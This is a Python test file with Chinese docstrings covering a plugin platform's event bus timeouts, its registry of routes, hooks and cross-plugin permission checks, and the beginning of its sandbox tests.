        """同步发布应调用订阅处理器并携带事件对象。"""
        handler = MagicMock()
        self.bus.subscribe('test.event', 'plugin1', handler)
        self.bus.publish_sync('test.event', {'key': 'value'})
        handler.assert_called_once()
        event = handler.call_args[0][0]
        self.assertEqual(event.name, 'test.event')
        self.assertEqual(event.data, {'key': 'value'})

    def test_publish_async_handler(self):
        """异步处理器应被事件总线正确等待执行。"""
        results = []

        async def handler(event):
            """记录事件数据到结果列表。"""
            results.append(event.data)

        self.bus.subscribe('test.event', 'plugin1', handler)
        asyncio.run(self.bus.publish('test.event', 'async_data'))
        self.assertEqual(results, ['async_data'])

    def test_publish_callable_returning_awaitable(self) -> None:
        """同步可调用包装器返回协程时，事件总线仍必须等待其执行完成。"""
        results: list[str] = []

        async def async_handler(event) -> None:
            """记录异步事件处理结果。"""
            results.append(str(event.data))

        def wrapped_handler(event):
            """模拟沙箱或装饰器生成的同步可调用包装器。"""
            return async_handler(event)

        self.bus.subscribe('test.event', 'plugin1', wrapped_handler)
        asyncio.run(self.bus.publish('test.event', 'wrapped_async_data'))

        self.assertEqual(results, ['wrapped_async_data'])

    def test_publish_no_subscribers(self):
        """无订阅者时发布应为无操作。"""
        asyncio.run(self.bus.publish('nonexistent.event', 'data'))

    def test_publish_honors_subscriber_timeout_beyond_default(self) -> None:
        """显式声明事件超时的订阅者，不得被默认 30s 预算提前中断。"""
        import time as time_module

        def slow_handler(event) -> None:
            """慢处理器桩：睡眠超过被压低的默认预算。"""
            time_module.sleep(0.12)

        self.bus.subscribe('test.event', 'plugin-slow', slow_handler, timeout_seconds=2.0)
        with patch('src.apps.plugin.core.event_bus._EVENT_HANDLER_TIMEOUT_SECONDS', 0.05):
            asyncio.run(self.bus.publish('test.event', 'ok', raise_on_error=True))

    def test_publish_rejects_timeout_above_execution_budget(self) -> None:
        """订阅超时不得超过执行预算或为非法值。"""
        with self.assertRaises(ValueError):
            self.bus.subscribe('test.event', 'plugin1', lambda _event: None, timeout_seconds=3601)
        with self.assertRaises(ValueError):
            self.bus.subscribe('test.event', 'plugin1', lambda _event: None, timeout_seconds=0)

    def test_publish_still_times_out_default_subscriber(self) -> None:
        """未声明预算的订阅者仍受默认短超时保护。"""
        from src.apps.plugin.core.event_bus import EventDeliveryError
        import time as time_module

        def slow_handler(_event) -> None:
            """慢处理器桩：睡眠超过被压低的默认预算。"""
            time_module.sleep(0.12)

        self.bus.subscribe('test.event', 'plugin-default', slow_handler)
        with patch('src.apps.plugin.core.event_bus._EVENT_HANDLER_TIMEOUT_SECONDS', 0.05):
            with self.assertRaises(EventDeliveryError) as raised:
                asyncio.run(self.bus.publish('test.event', 'data', raise_on_error=True))
        self.assertEqual(raised.exception.failed_plugins, ('plugin-default',))

    def test_publish_handler_exception(self):
        """处理器异常不应中断其他订阅者的投递。"""
        def bad_handler(event):
            """抛异常的桩处理器。"""
            raise RuntimeError('boom')
        self.bus.subscribe('test.event', 'plugin1', bad_handler)
        asyncio.run(self.bus.publish('test.event', 'data'))

    def test_publish_sync_strict_raises_after_delivering_other_handlers(self):
        """严格同步发布应先投递其他处理器再抛出交付错误。"""
        from src.apps.plugin.core.event_bus import EventDeliveryError

        received = []

        def bad_handler(event):
            """抛异常的桩处理器。"""
            raise RuntimeError('boom')

        self.bus.subscribe('test.event', 'plugin1', bad_handler)
        self.bus.subscribe('test.event', 'plugin2', lambda event: received.append(event.data))

        with self.assertRaises(EventDeliveryError) as raised:
            self.bus.publish_sync_strict('test.event', 'data')

        self.assertEqual(raised.exception.failed_plugins, ('plugin1',))
        self.assertEqual(received, ['data'])

    def test_publish_sync_strict_raises_inside_running_event_loop(self):
        """运行中的事件循环内严格同步发布也应抛出交付错误。"""
        from src.apps.plugin.core.event_bus import EventDeliveryError

        def bad_handler(event):
            """抛异常的桩处理器。"""
            raise RuntimeError('boom')

        async def publish_from_running_loop():
            """在运行中的事件循环内触发严格同步发布。"""
            self.bus.subscribe('test.event', 'plugin1', bad_handler)
            self.bus.publish_sync_strict('test.event', 'data')

        with self.assertRaises(EventDeliveryError):
            asyncio.run(publish_from_running_loop())

    def test_is_valid_event_name_builtin(self):
        """内置事件名应通过校验。"""
        self.assertTrue(self.bus.is_valid_event_name('node.online'))

    def test_is_valid_event_name_custom(self):
        """插件命名空间的自定义事件名应通过校验。"""
        self.assertTrue(self.bus.is_valid_event_name('myplugin:data_ready'))

    def test_is_valid_event_name_invalid(self):
        """不符合命名规范的事件名应被拒绝。"""
        self.assertFalse(self.bus.is_valid_event_name('invalid'))

    def test_register_custom_event(self):
        """注册自定义事件后应出现在事件列表中。"""
        self.bus.register_custom_event('myplugin:custom')
        self.assertIn('myplugin:custom', self.bus._builtin_events)

    def test_register_custom_event_invalid(self):
        """非法自定义事件名注册应抛 ValueError。"""
        with self.assertRaises(ValueError):
            self.bus.register_custom_event('invalid')

    def test_get_all_events(self):
        """事件列表应包含内置事件。"""
        events = self.bus.get_all_events()
        self.assertIsInstance(events, list)
        self.assertIn('node.online', events)

    def test_publish_sync_no_loop(self) -> None:
        """无线程事件循环时，同步发布必须完整等待异步发布协程。

        publish_sync 对无订阅者事件有 no-op 快速路径（直接返回、不走
        asyncio.run）：必须先注册订阅者，否则 publish 根本不会被调用，
        断言验证的是一条从未真实执行的路径。
        """
        self.bus.subscribe('test.event', 'test-plugin', lambda _event: None)
        with patch.object(self.bus, 'publish', new_callable=AsyncMock) as mock_publish:
            self.bus.publish_sync('test.event', 'data')

        mock_publish.assert_awaited_once_with('test.event', 'data', 'system')

    def test_event_object(self):
        """Event 对象应携带名称、数据、来源与时间戳。"""
        from src.apps.plugin.core.event_bus import Event
        e = Event('test', {'k': 'v'}, 'plugin1')
        self.assertEqual(e.name, 'test')
        self.assertEqual(e.data, {'k': 'v'})
        self.assertEqual(e.source_plugin, 'plugin1')
        self.assertIsInstance(e.timestamp, float)


class PluginRegistryTests(BaseTestCase):
    """PluginRegistry 行为测试：插件注册、节点 action、路由与跨插件调用。"""

    def setUp(self):
        """重置单例并构造独立 PluginRegistry 实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.registry import PluginRegistry
        self.registry = PluginRegistry()

    def tearDown(self):
        """测试后重置单例，避免污染其他用例。"""
        super().tearDown()
        _reset_singletons()

    def _make_plugin(self, plugin_id='test-plugin'):
        """构造带 plugin_id 的 mock 插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.plugin_id = plugin_id
        return mock_plugin

    def _make_context(self, plugin_id, permissions, sandbox_disabled=True):
        """构造指定权限与沙箱状态的插件上下文。"""
        from src.apps.plugin.base import PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        return PluginContext(
            plugin_id=plugin_id,
            event_bus=EventBus(),
            registry=self.registry,
            permissions=permissions,
            plugin_dir=f'/tmp/{plugin_id}',
            sandbox_disabled=sandbox_disabled,
        )

    def _load_backend_class(self, plugin_dir, class_name):
        """从外置插件目录动态加载 backend 模块并返回指定类。"""
        root_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..', '..'))
        backend_path = os.path.join(root_dir, 'plugins', plugin_dir, 'backend', '__init__.py')
        module_name = f"_test_{plugin_dir.replace('-', '_')}_backend"
        spec = importlib.util.spec_from_file_location(module_name, backend_path)
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        return getattr(module, class_name)

    def test_singleton(self):
        """重复构造应返回同一单例实例。"""
        from src.apps.plugin.core.registry import PluginRegistry
        r2 = PluginRegistry()
        self.assertIs(self.registry, r2)

    def test_register_and_get_plugin(self):
        """注册后应能取回插件实例与上下文。"""
        plugin = self._make_plugin('p1')
        ctx = MagicMock()
        self.registry.register_plugin(plugin, ctx)
        self.assertIs(self.registry.get_plugin('p1'), plugin)
        self.assertIs(self.registry.get_context('p1'), ctx)

    def test_get_plugin_not_found(self):
        """未注册插件应返回 None。"""
        self.assertIsNone(self.registry.get_plugin('nonexistent'))

    def test_unregister_plugin(self):
        """注销插件后应查不到该插件。"""
        plugin = self._make_plugin('p1')
        self.registry.register_plugin(plugin, MagicMock())
        self.registry.unregister_plugin('p1')
        self.assertIsNone(self.registry.get_plugin('p1'))

    def test_unregister_plugin_removes_dynamic_ws_routes(self):
        """注销插件应同时移除其动态 WebSocket 路由。"""
        from channels.generic.websocket import AsyncJsonWebsocketConsumer
        from src.apps.plugin.core.dynamic_ws_router import get_dynamic_ws_router

        class DummyConsumer(AsyncJsonWebsocketConsumer):
            """占位 consumer：仅用于验证路由清理。"""
            pass

        router = get_dynamic_ws_router()
        router.register_route('p1', 'chat', DummyConsumer)

        self.assertIn('p1', router.get_all_routes())

        self.registry.unregister_plugin('p1')

        self.assertNotIn('p1', router.get_all_routes())

    def test_unregister_plugin_removes_all_plugin_package_modules(self):
        """插件卸载必须清除入口与全部子模块，保证热重载读取新代码。"""
        from types import ModuleType

        plugin_id = 'sample-plugin'
        plugin_module_names = (
            'plugins.sample-plugin',
            'plugins.sample-plugin.backend',
            'plugins.sample-plugin.backend.services',
            'plugins.sample-plugin.backend.services.jobs',
        )
        unrelated_module_name = 'plugins.sample-plugin-tools.backend'
        for module_name in (*plugin_module_names, unrelated_module_name):
            sys.modules[module_name] = ModuleType(module_name)
        self.registry.store_plugin_module(plugin_id, 'plugins.sample-plugin.backend')

        try:
            self.registry.unregister_plugin(plugin_id)

            for module_name in plugin_module_names:
                self.assertNotIn(module_name, sys.modules)
            self.assertIn(unrelated_module_name, sys.modules)
        finally:
            for module_name in (*plugin_module_names, unrelated_module_name):
                sys.modules.pop(module_name, None)

    def test_unregister_cleans_all_data(self):
        """注销插件应清理全部注册数据。"""
        plugin = self._make_plugin('p1')
        self.registry.register_plugin(plugin, MagicMock())
        self.registry.register_node_action('p1', 'act1', MagicMock())
        self.registry.register_api_route('p1', '/test', MagicMock())
        self.registry.register_frontend_component('p1', 'comp', 'widget', 'entry.js')
        self.registry.register_config_entry('p1', 'Config', 'Config.vue')
        self.registry.register_plugin_dependencies('p1', [{'id': 'dep', 'version': '', 'optional': False}])
        self.registry.register_plugin_api('p1', 'get_status', MagicMock())
        self.registry.register_plugin_hook('p1', 'before_sync', MagicMock())
        self.registry.unregister_plugin('p1')
        self.assertIsNone(self.registry.get_plugin('p1'))
        self.assertEqual(self.registry.get_all_api_routes(), {})
        self.assertEqual(self.registry.get_all_config_entries(), {})
        self.assertEqual(self.registry.get_plugin_dependencies('p1'), [])
        self.assertEqual(self.registry.get_all_plugin_apis(), {})
        self.assertEqual(self.registry.get_all_plugin_hooks(), {})

    def test_get_all_plugins(self):
        """应返回全部已注册插件。"""
        p1 = self._make_plugin('p1')
        p2 = self._make_plugin('p2')
        self.registry.register_plugin(p1, MagicMock())
        self.registry.register_plugin(p2, MagicMock())
        all_p = self.registry.get_all_plugins()
        self.assertEqual(len(all_p), 2)

    def test_register_node_action(self):
        """注册节点 action 后应能按全名取回。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'act1', handler, needs_signature=True)
        action = self.registry.get_node_action('plugin:p1:act1')
        self.assertIsNotNone(action)
        self.assertEqual(action['handler'], handler)
        self.assertTrue(action['needs_signature'])

    def test_plugin_action_needs_signature(self):
        """签名标记应如实反映 action 注册声明。"""
        self.registry.register_node_action('p1', 'act1', MagicMock(), needs_signature=True)
        self.assertTrue(self.registry.plugin_action_needs_signature('plugin:p1:act1'))
        self.assertFalse(self.registry.plugin_action_needs_signature('plugin:p1:missing'))

    def test_sign_util_uses_plugin_action_signature_flag(self):
        """signUtil 应复用注册表的 action 签名标记。"""
        self.registry.register_node_action('p1', 'act1', MagicMock(), needs_signature=True)
        from src.util.signUtil import needs_signature
        self.assertTrue(needs_signature('plugin:p1:act1'))
        self.assertFalse(needs_signature('plugin:p1:missing'))

    def test_unregister_node_action(self):
        """注销节点 action 后应查不到。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'act1', handler)
        self.registry.unregister_node_action('p1', 'act1')
        self.assertIsNone(self.registry.get_node_action('plugin:p1:act1'))

    def test_unregister_node_action_cleans_empty_plugin(self):
        """注销最后一个 action 后应清理空的插件条目。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'act1', handler)
        self.registry.unregister_node_action('p1', 'act1')
        self.assertNotIn('p1', self.registry._node_actions)

    def test_get_node_action_not_found(self):
        """未注册的节点 action 应返回 None。"""
        self.assertIsNone(self.registry.get_node_action('plugin:p1:nonexistent'))

    def test_get_all_node_actions(self):
        """应返回全部已注册节点 action。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'act1', handler)
        self.registry.register_node_action('p1', 'act2', handler)
        actions = self.registry.get_all_node_actions()
        self.assertEqual(len(actions), 2)

    def test_register_api_route(self):
        """注册 API 路由后应能查询到路径与方法。"""
        handler = MagicMock()
        self.registry.register_api_route('p1', '/test', handler, ['GET'])
        routes = self.registry.get_all_api_routes()
        self.assertIn('p1', routes)
        self.assertEqual(len(routes['p1']), 1)
        self.assertEqual(routes['p1'][0]['path'], 'test')
        self.assertEqual(routes['p1'][0]['methods'], ['GET'])

    def test_register_api_route_default_methods(self):
        """未声明方法时路由默认允许 GET 与 POST。"""
        handler = MagicMock()
        self.registry.register_api_route('p1', '/test', handler)
        routes = self.registry.get_all_api_routes()
        self.assertEqual(routes['p1'][0]['methods'], ['GET', 'POST'])

    def test_register_multiple_routes(self):
        """同一插件可注册多条 API 路由。"""
        self.registry.register_api_route('p1', '/a', MagicMock())
        self.registry.register_api_route('p1', '/b', MagicMock())
        routes = self.registry.get_all_api_routes()
        self.assertEqual(len(routes['p1']), 2)

    def test_register_frontend_component(self):
        """注册前端组件应保留菜单与 props 元数据。"""
        self.registry.register_frontend_component(
            'p1', 'comp1', 'widget', 'entry.js',
            route_path='/comp', menu_title='Comp', menu_icon='icon',
            menu_order=1, props={'key': 'val'}
        )
        comps = self.registry.get_all_frontend_components()
        self.assertIn('p1', comps)
        self.assertEqual(len(comps['p1']), 1)
        self.assertEqual(comps['p1'][0]['component_name'], 'comp1')
        self.assertEqual(comps['p1'][0]['props'], {'key': 'val'})

    def test_get_all_frontend_components_empty(self):
        """无组件注册时应返回空字典。"""
        self.assertEqual(self.registry.get_all_frontend_components(), {})

    def test_get_all_frontend_components_injects_plugin_version(self):
        """未声明 frontend_version 时用插件版本兜底，避免前端缓存永不失效。"""
        from types import SimpleNamespace

        self.registry.register_frontend_component(
            'p1', 'PageWithoutVersion', 'page', 'Page.vue', title='页面',
        )
        self.registry.register_frontend_component(
            'p1', 'PageWithVersion', 'page', 'Other.vue', title='另一页',
        )
        self.registry._frontend_components['p1'][1]['frontend_version'] = 'manual-v2'
        self.registry._plugins['p1'] = SimpleNamespace(version='0.9.3')

        components = self.registry.get_all_frontend_components()['p1']

        self.assertEqual(components[0]['frontend_version'], '0.9.3')
        self.assertEqual(components[1]['frontend_version'], 'manual-v2')

    def test_register_config_entry(self):
        """注册配置入口应保留组件名、入口文件与 props。"""
        self.registry.register_config_entry(
            'p1',
            'ConfigPage',
            'ConfigPage.vue',
            title='配置',
            icon='settings',
            props={'tab': 'general'},
        )
        entry = self.registry.get_config_entry('p1')
        self.assertEqual(entry['plugin_id'], 'p1')
        self.assertEqual(entry['component_name'], 'ConfigPage')
        self.assertEqual(entry['component_type'], 'config')
        self.assertEqual(entry['entry_file'], 'ConfigPage.vue')
        self.assertEqual(entry['props'], {'tab': 'general'})

    def test_register_config_entry_rejects_path_traversal(self):
        """配置入口路径穿越应被拒绝。"""
        with self.assertRaises(ValueError):
            self.registry.register_config_entry('p1', 'ConfigPage', '../ConfigPage.vue')

    def test_call_plugin_api_requires_declared_dependency_and_scoped_approval(self):
        """跨插件 API 调用需声明依赖并获得作用域审批。"""
        caller = self._make_plugin('caller')
        target = self._make_plugin('target')
        caller_ctx = self._make_context('caller', ['plugin.api', 'plugin.api:target.get_status'])
        target_ctx = self._make_context('target', ['plugin.api'])

        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies('caller', [{'id': 'target', 'version': '', 'optional': False}])
        self.registry.register_plugin_api('target', 'get_status', lambda: {'ok': True})
        self.create_plugin(name='target', status='enabled')

        self.assertEqual(
            self.registry.call_plugin_api('caller', 'target', 'get_status'),
            {'ok': True},
        )

    def test_call_plugin_api_allows_scoped_wildcard_approval(self):
        """作用域通配审批应放行对应插件的全部 API。"""
        caller = self._make_plugin('caller')
        target = self._make_plugin('target')
        caller_ctx = self._make_context('caller', ['plugin.api', 'plugin.api:target.*'])
        target_ctx = self._make_context('target', ['plugin.api'])

        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies('caller', [{'id': 'target', 'version': '', 'optional': False}])
        self.registry.register_plugin_api('target', 'get_status', lambda: {'ok': True})
        self.create_plugin(name='target', status='enabled')

        self.assertEqual(
            self.registry.call_plugin_api('caller', 'target', 'get_status'),
            {'ok': True},
        )

    def test_call_plugin_api_allows_reverse_dependency_with_scoped_approval(self):
        """反向依赖与作用域审批同时满足时应放行跨插件 API。"""
        caller = self._make_plugin('provider-core')
        target = self._make_plugin('dependent-scheduler')
        caller_ctx = self._make_context(
            'provider-core',
            ['plugin.api', 'plugin.api:dependent-scheduler.get_status'],
        )
        target_ctx = self._make_context('dependent-scheduler', ['plugin.api'])

        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies(
            'dependent-scheduler',
            [{'id': 'provider-core', 'version': '', 'optional': False}],
        )
        self.registry.register_plugin_api('dependent-scheduler', 'get_status', lambda: {'ok': True})
        self.create_plugin(name='dependent-scheduler', status='enabled')

        self.assertEqual(
            self.registry.call_plugin_api('provider-core', 'dependent-scheduler', 'get_status'),
            {'ok': True},
        )

    def test_call_plugin_api_blocks_base_permission_without_scoped_approval(self):
        """仅有基础 plugin.api 权限而无作用域审批时应阻止调用。"""
        caller = self._make_plugin('caller')
        target = self._make_plugin('target')
        caller_ctx = self._make_context('caller', ['plugin.api'])
        target_ctx = self._make_context('target', ['plugin.api'])

        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies('caller', [{'id': 'target', 'version': '', 'optional': False}])
        self.registry.register_plugin_api('target', 'get_status', lambda: {'ok': True})
        self.create_plugin(name='target', status='enabled')

        with self.assertRaises(PermissionError):
            self.registry.call_plugin_api('caller', 'target', 'get_status')

    def test_call_plugin_api_blocks_undeclared_dependency(self):
        """未声明依赖关系时应阻止跨插件 API 调用。"""
        caller = self._make_plugin('caller')
        target = self._make_plugin('target')
        caller_ctx = self._make_context('caller', ['plugin.api', 'plugin.api:target.get_status'])
        target_ctx = self._make_context('target', ['plugin.api'])
        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_api('target', 'get_status', lambda: {'ok': True})
        self.create_plugin(name='target', status='enabled')

        with self.assertRaises(PermissionError):
            self.registry.call_plugin_api('caller', 'target', 'get_status')

    def test_register_and_trigger_plugin_hook(self):
        """注册 Hook 后触发应返回处理器结果。"""
        caller = self._make_plugin('caller')
        target = self._make_plugin('target')
        caller_ctx = self._make_context('caller', ['plugin.hook', 'plugin.hook:target.before_sync'])
        target_ctx = self._make_context('target', ['plugin.hook'])
        hook = MagicMock(return_value={'accepted': True})
        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies('caller', [{'id': 'target', 'version': '', 'optional': False}])
        self.registry.register_plugin_hook('target', 'before_sync', hook)
        self.create_plugin(name='target', status='enabled')

        result = self.registry.trigger_plugin_hook('caller', 'target', 'before_sync', {'id': 1})

        self.assertEqual(result, {'accepted': True})
        hook.assert_called_once_with({'id': 1})

    def test_trigger_plugin_hook_allows_django_orm_internals_but_blocks_plugin_reflection(self):
        """见 ``PluginRegistryTransactionalTests``：沙箱执行需真实提交事务。"""
        self.skipTest('已在 PluginRegistryTransactionalTests 中以事务型用例覆盖')

    def test_invoke_plugin_callable_async_allows_platform_reflection(self):
        """插件可调用对象的异步执行应允许平台反射。"""
        target = self._make_plugin('target')
        target_ctx = self._make_context('target', ['plugin.hook'], sandbox_disabled=False)

        def platform_helper(func):
            """框架侧反射助手：读取回调签名。"""
            import inspect
            return str(inspect.signature(func))

        namespace = {
            '__name__': 'plugins.target.backend',
            'platform_helper': platform_helper,
        }
        exec(
            'def reflect_hook(payload):\n'
            '    def callback(value: int = 1) -> int:\n'
            '        return value\n'
            '    return platform_helper(callback)\n',
            namespace,
        )

        self.registry.register_plugin(target, target_ctx)

        result = asyncio.run(self.registry._invoke_plugin_callable_async(
            'target',
            namespace['reflect_hook'],
            {},
        ))

        self.assertIn('value', result)

    def test_trigger_plugin_hook_allows_reverse_scoped_approval(self):
        """反向依赖获作用域审批后应可触发对方 Hook。"""
        caller = self._make_plugin('captcha-gateway')
        target = self._make_plugin('captcha-turnstile')
        caller_ctx = self._make_context('captcha-gateway', ['plugin.hook'])
        target_ctx = self._make_context(
            'captcha-turnstile',
            ['plugin.hook', 'plugin.hook:captcha-gateway.verify'],
        )
        hook = MagicMock(return_value={'success': True})

        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies(
            'captcha-turnstile',
            [{'id': 'captcha-gateway', 'version': '', 'optional': False}],
        )
        self.registry.register_plugin_hook('captcha-turnstile', 'verify', hook)
        self.create_plugin(name='captcha-turnstile', status='enabled')

        result = self.registry.trigger_plugin_hook(
            'captcha-gateway',
            'captcha-turnstile',
            'verify',
            {'token': 'abc'},
        )

        self.assertEqual(result, {'success': True})
        hook.assert_called_once_with({'token': 'abc'})

    def test_trigger_plugin_hook_allows_direct_scoped_approval_with_reverse_dependency(self):
        """直接作用域审批加反向依赖应可触发 Hook。"""
        caller = self._make_plugin('captcha-gateway')
        target = self._make_plugin('captcha-traditional')
        caller_ctx = self._make_context(
            'captcha-gateway',
            ['plugin.hook', 'plugin.hook:captcha-traditional.verify'],
        )
        target_ctx = self._make_context('captcha-traditional', ['plugin.hook'])
        hook = MagicMock(return_value={'success': True})

        self.registry.register_plugin(caller, caller_ctx)
        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_dependencies(
            'captcha-traditional',
            [{'id': 'captcha-gateway', 'version': '', 'optional': False}],
        )
        self.registry.register_plugin_hook('captcha-traditional', 'verify', hook)
        self.create_plugin(name='captcha-traditional', status='enabled')

        result = self.registry.trigger_plugin_hook(
            'captcha-gateway',
            'captcha-traditional',
            'verify',
            {'answer': 'abc'},
        )

        self.assertEqual(result, {'success': True})
        hook.assert_called_once_with({'answer': 'abc'})

    def test_captcha_registry_uses_provider_plugin_id_for_verify_hook(self):
        """验证码注册表应使用 provider 插件 id 触发 verify Hook。"""
        from src.apps.core.captcha.registry import captcha_registry
        from src.apps.plugin.core.manager import plugin_manager

        captcha_registry.clear()
        plugin_manager._registry = self.registry
        adapter = self._make_plugin('captcha-turnstile')
        adapter_ctx = self._make_context('captcha-turnstile', ['plugin.hook'])
        verify = MagicMock(return_value={'success': True})

        self.registry.register_plugin(adapter, adapter_ctx)
        self.registry.register_plugin_hook('captcha-turnstile', 'verify', verify)
        self.create_plugin(name='captcha-turnstile', status='enabled')

        result = captcha_registry._verify_with_provider(
            {'id': 'turnstile', 'type': 'turnstile', 'plugin_id': 'captcha-turnstile'},
            {'provider': 'turnstile', 'token': 'abc'},
            {'ip': '127.0.0.1'},
        )

        self.assertEqual(result, {'success': True})
        verify.assert_called_once_with({'provider': 'turnstile', 'token': 'abc'}, {'ip': '127.0.0.1'})

    def test_captcha_registry_reports_provider_error_for_disabled_adapter(self):
        """适配器未启用时验证码注册表应报告 provider 错误。"""
        from src.apps.core.captcha.registry import captcha_registry
        from src.apps.plugin.core.manager import plugin_manager

        captcha_registry.clear()
        plugin_manager._registry = self.registry
        adapter = self._make_plugin('captcha-traditional')
        adapter_ctx = self._make_context('captcha-traditional', ['plugin.hook'])

        self.registry.register_plugin(adapter, adapter_ctx)
        self.registry.register_plugin_hook('captcha-traditional', 'verify', MagicMock(return_value={'success': True}))
        self.create_plugin(name='captcha-traditional', status='disabled')

        result = captcha_registry._verify_with_provider(
            {'id': 'traditional', 'type': 'traditional', 'plugin_id': 'captcha-traditional'},
            {'provider': 'traditional', 'challenge_id': 'c1', 'answer': 'abc'},
            {'ip': '127.0.0.1'},
        )

        self.assertFalse(result['success'])
        self.assertEqual(result['code'], 'CAPTCHA_PROVIDER_ERROR')
        self.assertIn('未启用', result['msg'])

    def test_captcha_registry_delegates_traditional_challenge_to_adapter_hook(self):
        """传统验证码 challenge 应委托适配器 Hook 生成。"""
        from src.apps.core.captcha.registry import captcha_registry
        from src.apps.plugin.core.manager import plugin_manager

        captcha_registry.clear()
        plugin_manager._registry = self.registry
        adapter = self._make_plugin('captcha-traditional')
        adapter_ctx = self._make_context('captcha-traditional', ['plugin.hook'])
        challenge = MagicMock(return_value={
            'challenge_id': 'challenge-1',
            'image': 'data:image/svg+xml;base64,abc',
            'expires_in': 300,
        })

        self.registry.register_plugin(adapter, adapter_ctx)
        self.registry.register_plugin_hook('captcha-traditional', 'challenge', challenge)
        self.create_plugin(name='captcha-traditional', status='enabled')

        result = captcha_registry._public_challenge({
            'id': 'traditional',
            'name': '传统图形验证码',
            'type': 'traditional',
            'plugin_id': 'captcha-traditional',
            'challenge_hook': 'challenge',
            'enabled': True,
            'configured': True,
            'missing_config': [],
            'client_config': {},
        })

        self.assertEqual(result['id'], 'traditional')
        self.assertEqual(result['type'], 'traditional')
        self.assertEqual(result['challenge_id'], 'challenge-1')
        self.assertEqual(result['image'], 'data:image/svg+xml;base64,abc')
        challenge.assert_called_once()

    def test_store_plugin_module(self):
        """存储插件模块引用后应可按插件 id 查询。"""
        self.registry.store_plugin_module('p1', 'plugins.p1.backend')
        self.assertEqual(self.registry._plugin_modules['p1'], 'plugins.p1.backend')

    @patch('src.apps.plugin.models.Plugin')
    def test_get_frontend_components_for_menu(self, MockModel):
        """菜单组件目录应只包含启用插件的合规组件。"""
        MockModel.objects.filter.return_value.values_list.return_value = ['active_plugin']
        self.registry.register_frontend_component(
            'active_plugin', 'comp1', 'widget', 'entry.js',
            menu_title='Active',
            menu_section='system',
            menu_title_key='plugin.active_plugin.menu.title',
        )
        self.registry.register_frontend_component(
            'disabled_plugin', 'comp2', 'widget', 'entry2.js',
            menu_title='Disabled',
            menu_section='system',
            menu_title_key='plugin.disabled_plugin.menu.title',
        )
        result = self.registry.get_frontend_components_for_menu()
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0]['plugin_id'], 'active_plugin')

    @patch('src.apps.plugin.models.Plugin')
    def test_get_frontend_components_for_menu_excludes_policy_violations(self, MockModel):
        """菜单声明违规（缺分组/缺标题键）的组件被目录排除，页面组件仍注册。"""
        MockModel.objects.filter.return_value.values_list.return_value = ['active_plugin']
        self.registry.register_frontend_component(
            'active_plugin', 'valid', 'widget', 'valid.js',
            menu_title='Valid',
            menu_section='system',
            menu_title_key='plugin.active_plugin.menu.valid',
        )
        self.registry.register_frontend_component(
            'active_plugin', 'violating', 'widget', 'violating.js',
            menu_title='Violating',
        )
        result = self.registry.get_frontend_components_for_menu()
        self.assertEqual([item['component_name'] for item in result], ['valid'])
        issues = self.registry.get_menu_policy_issues()
        self.assertIn('active_plugin', issues)
        registered = [comp['component_name'] for comp in self.registry._frontend_components['active_plugin']]
        self.assertIn('violating', registered)

    @patch('src.apps.plugin.models.Plugin')
    def test_get_frontend_components_by_type(self, MockModel):
        """按类型取组件应只返回启用插件的对应类型组件。"""
        MockModel.objects.filter.return_value.values_list.return_value = ['active_plugin']
        self.registry.register_frontend_component(
            'active_plugin', 'AgentButton', 'app_bar', 'AgentButton.vue',
            menu_order=10,
        )
        self.registry.register_frontend_component(
            'active_plugin', 'Page', 'page', 'Page.vue',
            menu_order=1,
        )
        self.registry.register_frontend_component(
            'disabled_plugin', 'DisabledButton', 'app_bar', 'DisabledButton.vue',
        )
        result = self.registry.get_frontend_components_by_type('app_bar')
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0]['component_name'], 'AgentButton')

    @patch('src.apps.plugin.models.Plugin')
    def test_get_global_frontend_components_by_type(self, MockModel):
        """全局类型组件应按 menu_order 返回。"""
        MockModel.objects.filter.return_value.values_list.return_value = ['active_plugin']
        self.registry.register_frontend_component(
            'active_plugin', 'GlobalDock', 'global', 'GlobalDock.vue',
            menu_order=20,
        )
        result = self.registry.get_frontend_components_by_type('global')
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0]['component_name'], 'GlobalDock')


class PluginSandboxTests(BaseTestCase):
    """PluginSandbox 行为测试：执行隔离、超时、文件与导入防护。"""

    def setUp(self):
        """重置单例并构造独立 PluginSandbox 实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.sandbox import PluginSandbox, PluginExecutionError
        self.sandbox = PluginSandbox()
        self.PluginExecutionError = PluginExecutionError

    def tearDown(self):
        """测试后重置单例，避免污染其他用例。"""
        super().tearDown()
        _reset_singletons()

    def test_singleton(self):
        """重复构造应返回同一单例实例。"""
        from src.apps.plugin.core.sandbox import PluginSandbox
        s2 = PluginSandbox()
        self.assertIs(self.sandbox, s2)

    def test_activate_deactivate(self):
        """激活应插入导入过滤器，停用应移除。"""
        self.sandbox.activate()
        from src.apps.plugin.core.sandbox import _PluginImportFinder
        found = any(isinstance(f, _PluginImportFinder) for f in sys.meta_path)
        self.assertTrue(found)
        self.sandbox.deactivate()
        found = any(isinstance(f, _PluginImportFinder) for f in sys.meta_path)
        self.assertFalse(found)

    def test_execute_safe_success(self):
        """正常执行应返回结果。"""
